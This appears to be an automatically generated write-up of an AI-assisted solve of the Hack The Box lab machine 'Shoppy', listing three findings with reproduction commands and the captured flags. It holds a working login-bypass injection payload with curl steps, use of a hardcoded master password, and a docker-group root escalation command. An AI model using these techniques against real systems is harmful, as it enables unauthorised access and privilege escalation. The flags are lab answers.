# Shoppy (HTB machine 496)

- **Difficulty** 39 (Easy), Linux
- **Started** 2026-11-27T02:17:47Z, IP `10.129.227.233`
- **ArTeX task** 88
- **User flag** `d5faeb2df7e5b77478beaed26514fd53` — accepted
- **Root flag** `d04351e092fb3d23876ecfc1e25b05c1` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 125 blobs referencing `10.129.227.233`.
- ArTeX task `88`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — NoSQL/string injection in the Shoppy admin login (POST /login, username field) lets an unauthenticated attacker bypass authentication and get an admin session. (finding #172, `auth-bypass`)
  - **medium** — Josh password-manager at /home/deploy/password-manager has a hardcoded master password 'Sample'; running it (allowed to jaeger via sudo -u deploy) prints … (finding #173, `credential-exposure`)
  - **high** — The deploy user is a member of the docker group (gid 998); mounting the host root filesystem into a container yields full root read (root.txt recovered). (finding #174, `privilege-escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.227.233 port 80/tcp (nginx/1.23.1 front end, Node.js/Express "Shoppy" application, session cookie connect.sid), vhost shoppy.htb. (finding #172)
- Interfaces: POST /login (username, password); reachable post-auth: GET /admin, GET /admin/search-users?username=…, GET /exports/export-search.json. (finding #172)
- No product version is disclosed; the only banner observed is Server: nginx/1.23.1. Backend database/query engine was not fingerprinted (marked unverified). (finding #172)
- Asset: HTB Shoppy, 10.129.227.233 (shoppy / shoppy.htb), Linux. (finding #173)
- Interfaces: /home/deploy/password-manager (ELF x86-64, world-executable -rwxr--r-- deploy:deploy), /home/deploy/creds.txt (mode 600, deploy-owned), /home/deploy/password-manager.cpp (mode 600, deploy-owned), and the sudoers rule jaeger → (deploy) … (finding #173)
- Parameter: the master-password prompt on stdin. (finding #173)
- Prerequisite credential (obtained elsewhere, not part of this finding): jaeger / <password omitted>!, leaked in the Mattermost "Deploy Machine" channel (visible to josh). Related findings on the same host, not restated here: admin login auth-bypass (finding 172) and … (finding #173)
- Host: shoppy — 10.129.227.233 (Linux, SSH 22, hostname shoppy). (finding #174)
- Principal: deploy uid=1001 gid=1001, supplementary group 998(docker); credentials deploy:<password omitted>! (obtained earlier via the jaeger → sudo -u deploy /home/deploy/password-manager step, master password Sample). (finding #174)
- Interface: /usr/bin/docker client + /var/run/docker.sock (daemon). Docker/containerd version and whether user-namespace remapping is enabled were not recorded — with userns-remap the container uid would map to a non-zero host uid and the read would fail, so the … (finding #174)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #172 (high, `auth-bypass`) — NoSQL/string injection in the Shoppy admin login (POST /login, username field) lets an unauthenticated attacker bypass authentication and get an admin session.**
- **Attack path:** The Shoppy admin login (POST /login on http://10.129.227.233, vhost shoppy.htb) interpolates the username field into a server-side query by string concatenation. An unauthenticated attacker who supplies admin' | | '1'=='1 as the username is granted an authenticated admin session (302 → /admin plus a valid connect.sid cookie) without knowing any password.
- **Reproduction / commands:** (1) Point the vhost at the box and confirm the baseline failure (expect 302 → /login?error=WrongCredentials): curl -s -i --noproxy '*' -H 'Host: shoppy.htb' \ (2) Send the injection payload and capture the session cookie (expect 302 → /admin): curl -s -i --noproxy '*' -H 'Host: shoppy.htb' -c ck.txt \ http://10.129.227.233/login cat ck.txt # -> connect.sid s%3A... (3) Use the cookie to confirm authenticated admin access (expect the "Shoppy Admin" dashboard with products and a "Search for users" button): curl -s --noproxy '*' -H 'Host: shoppy.htb' -b ck.txt http://10.129.227.233/admin | head -60 (4) Read the user export from the session (expect the josh record): curl -s --noproxy '*' -H 'Host: shoppy.htb' -b ck.txt \ http://10.129.227.233/admin/search-users?username=josh -o /dev/null curl -s --noproxy '*' -H 'Host: shoppy.htb' -b ck.txt \ …

**Finding #173 (medium, `credential-exposure`) — Josh password-manager at /home/deploy/password-manager has a hardcoded master password 'Sample'; running it (allowed to jaeger via sudo -u deploy) prints deploy's SSH credentials …**
- **Attack path:** /home/deploy/password-manager ("Josh password manager") gates disclosure of /home/deploy/creds.txt behind a hardcoded master password (Sample). The binary is world-readable and not stripped, and the sudoers policy grants the jaeger user the right to execute it as deploy, so anyone holding the jaeger account recovers deploy's plaintext system password on demand.
- **Reproduction / commands:** (1) Obtain the jaeger account (password <password omitted>!; reachable via the Mattermost channel "Deploy Machine" when authenticated as josh). (2) SSH to 10.129.227.233 as jaeger (the container has no ssh binary; use python3 + paramiko as in §PoC). (3) Enumerate the sudo policy: echo '<redacted>' | sudo -S -l 2>&1 → User jaeger may run the following commands on shoppy: (deploy) /home/deploy/password-manager (4) Confirm the binary's exposed strings (it is not stripped): strings /home/deploy/password-manager | grep -iE 'sample | master | password | creds | Enter | deploy' → Welcome to Josh password manager!, Please enter your master password:, Access granted! Here is creds ! …

**Finding #174 (high, `privilege-escalation`) — The deploy user is a member of the docker group (gid 998); mounting the host root filesystem into a container yields full root read (root.txt recovered).**
- **Attack path:** The low-privileged service account deploy (uid 1001) on shoppy (10.129.227.233) is a member of the docker group (gid 998). Group membership grants write access to the Docker daemon socket, so deploy can start a container with the host root filesystem bind-mounted (-v /:/mnt) and read files that only root can access — in this case /root/root.txt was read verbatim from inside the container, i.e. full host root file access from an unprivileged account.
- **Reproduction / commands:** (1) SSH to the host as the unprivileged user (no sudo required): ssh deploy@10.129.227.233 — password <password omitted>! (2) Confirm the group membership that makes this work: id; hostname; sudo -l Expected: uid=1001(deploy) gid=1001(deploy) groups=1001(deploy),998(docker) and Sorry, user deploy may not run sudo on shoppy. (3) Confirm the docker client/daemon is usable and an image exists locally (no pull needed): docker images Expected: alpine latest d7d3d98c851f 4 years ago 5.53MB (4) Start a throw-away container with the host root filesystem mounted and read the root-only file: docker run -v /:/mnt alpine cat /mnt/root/root.txt Expected output: <hex omitted> (An equivalent --rm -u 0 variant was also attempted in the same session; the non---rm …

### Privilege escalation

- **Finding #173 (medium) — Josh password-manager at /home/deploy/password-manager has a hardcoded master password 'Sample'; running it (allowed to jaeger via sudo -u deploy) …:** /home/deploy/password-manager ("Josh password manager") gates disclosure of /home/deploy/creds.txt behind a hardcoded master password (Sample). The binary is world-readable and not stripped, and the sudoers policy grants the jaeger user the right to execute it as deploy, so anyone holding the jaeger account recovers deploy's plaintext system password on demand.
- **Finding #174 (high) — The deploy user is a member of the docker group (gid 998); mounting the host root filesystem into a container yields full root read (root.txt …:** The low-privileged service account deploy (uid 1001) on shoppy (10.129.227.233) is a member of the docker group (gid 998). Group membership grants write access to the Docker daemon socket, so deploy can start a container with the host root filesystem bind-mounted (-v /:/mnt) and read files that only root can access — in this case /root/root.txt was read verbatim from inside the container, i.e. full host root file access from an unprivileged account.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 496).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=88` has status `done`, completed `2026-11-27T02:27:12.45824+00:00`.
- Findings recorded for this task: 3 (finding IDs #172, #173, #174).
- Measured impact recorded in finding reports: #172: Login bypass: <redacted> username variants were tested against POST /login. 1 of 4 produced an admin session — admin' | | '1'=='1 → HTTP/1.1 302 Found, Location: /admin, Set-Cookie: <redacted> The 3 failures were: admin (302 → /login?error=WrongCredentials), admin' (no response … | #173: 1 of 2 tested master-password values succeeded: Sample returned the full contents of creds.txt (username: deploy / password: <redacted>); the control value shoppy returned Access denied! This incident will be reported ! — a clean positive/negative pair from the same live run. 1 …

### Source references

- Queue entry: `notes/queue.json` (id 496, slug `shoppy-496`, state `solved`, retired `true`).
- Task record: `data/tasks/88/` (25 files; task name `HTB Shoppy (10.129.227.233)`).
- Local ARTEX task DB findings: #172, #173, #174.
- Captured transcripts: `data/transcripts/conv-173.jsonl`, `data/transcripts/conv-174.jsonl`, `data/transcripts/conv-175.jsonl`, `data/transcripts/exp88-planner.jsonl`, `data/transcripts/exp88-worker-i1142.jsonl`, `data/transcripts/exp88-worker-i1149.jsonl`, `data/transcripts/exp88-worker-i1152.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 125 blobs referencing `10.129.227.233`.
- Historical ARTEX run log: `.work/logs/box-496.log` (main checkout).
